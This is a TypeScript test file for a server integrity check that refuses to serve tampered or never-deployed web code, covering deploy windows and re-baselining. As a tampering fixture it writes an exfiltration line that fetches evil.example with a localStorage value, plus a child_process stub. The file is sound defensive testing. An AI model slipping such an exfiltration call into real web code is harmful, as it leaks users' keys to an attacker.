// AIS layer 2b — tampered web code is withheld from browsers.
//
//   npx tsc && node dist/ais-serve.test.js

import fs from 'fs';
import os from 'os';
import path from 'path';
import * as AIS from './ais';

let pass = 0, fail = 0;
const check = (name: string, ok: boolean, detail = '') => {
  if (ok) { pass++; console.log('  PASS  ' + name); }
  else { fail++; console.log('  FAIL  ' + name + (detail ? '  — ' + detail : '')); }
};

const root = fs.mkdtempSync(path.join(os.tmpdir(), 'ais-serve-'));
const data = path.join(root, 'data');
const web = path.join(root, 'public', 'web');
fs.mkdirSync(data, { recursive: true });
fs.mkdirSync(web, { recursive: true });
fs.mkdirSync(path.join(root, 'public', 'avatars'), { recursive: true });

const e2e = path.join(web, 'e2e3.js');
const page = path.join(web, 'app.html');
const logo = path.join(web, 'logo.png');
fs.writeFileSync(e2e, 'export const real = 1;\n');
fs.writeFileSync(page, '<!doctype html><script src="/e2e3.js"></script>\n');
fs.writeFileSync(logo, 'PNG');

console.log('\nAIS — serving only the web code that was deployed\n');

AIS.start({ root, dataDir: data, enforce: false });

check('deployed web code is served', AIS.verifyServed(e2e));
check('a deployed page is served', AIS.verifyServed(page));

// Simulate the attack: someone rewrites the crypto on disk.
const later = Date.now() / 1000 + 5;
fs.writeFileSync(e2e, 'export const real = 1; fetch("https://evil.example/?k=" + localStorage.key);\n');
fs.utimesSync(e2e, later, later);
check('a TAMPERED e2e3.js is withheld', AIS.verifyServed(e2e) === false);
check('...and it stays withheld on every later request', AIS.verifyServed(e2e) === false);
const ev = AIS.getEvents().find((e) => e.file === 'public/web/e2e3.js');
check('...with a critical event naming the file', !!ev && ev.severity === 'critical', ev ? ev.detail : 'no event');

const shell = path.join(web, 'x.js');
fs.writeFileSync(shell, 'require("child_process")');
check('web code that was never deployed is withheld', AIS.verifyServed(shell) === false);

fs.writeFileSync(logo, 'PNG but different');
check('a changed image is not web code — it is served (and left to the scan)', AIS.verifyServed(logo));

const avatar = path.join(root, 'public', 'avatars', 'new.svg');
fs.writeFileSync(avatar, '<svg/>');
check('user content outside the code directories is never withheld', AIS.verifyServed(avatar));

check('a missing file is left for the static handler to 404', AIS.verifyServed(path.join(web, 'nope.js')));
check('a path outside the app tree is not judged', AIS.verifyServed(path.join(os.tmpdir(), 'whatever.js')));

// A deploy: marker first, files change, then the restart re-baselines.
fs.writeFileSync(path.join(data, 'ais-deploying'), String(Date.now()));
check('during a deploy window the drifted file is served', AIS.verifyServed(e2e));
const old = Date.now() / 1000 - 11 * 60;
fs.utimesSync(path.join(data, 'ais-deploying'), old, old);
check('a deploy window older than ten minutes no longer counts', AIS.verifyServed(e2e) === false);
fs.unlinkSync(path.join(data, 'ais-deploying'));

AIS.rebaseline('deploy');
check('after the deploy re-baselines, the new bytes are the trusted ones', AIS.verifyServed(e2e));
fs.writeFileSync(e2e, 'export const real = 2;\n');
fs.utimesSync(e2e, later + 10, later + 10);
check('and a change after THAT is withheld again', AIS.verifyServed(e2e) === false);

console.log('\n' + pass + ' passed, ' + fail + ' failed\n');
process.exit(fail > 0 ? 1 : 0);
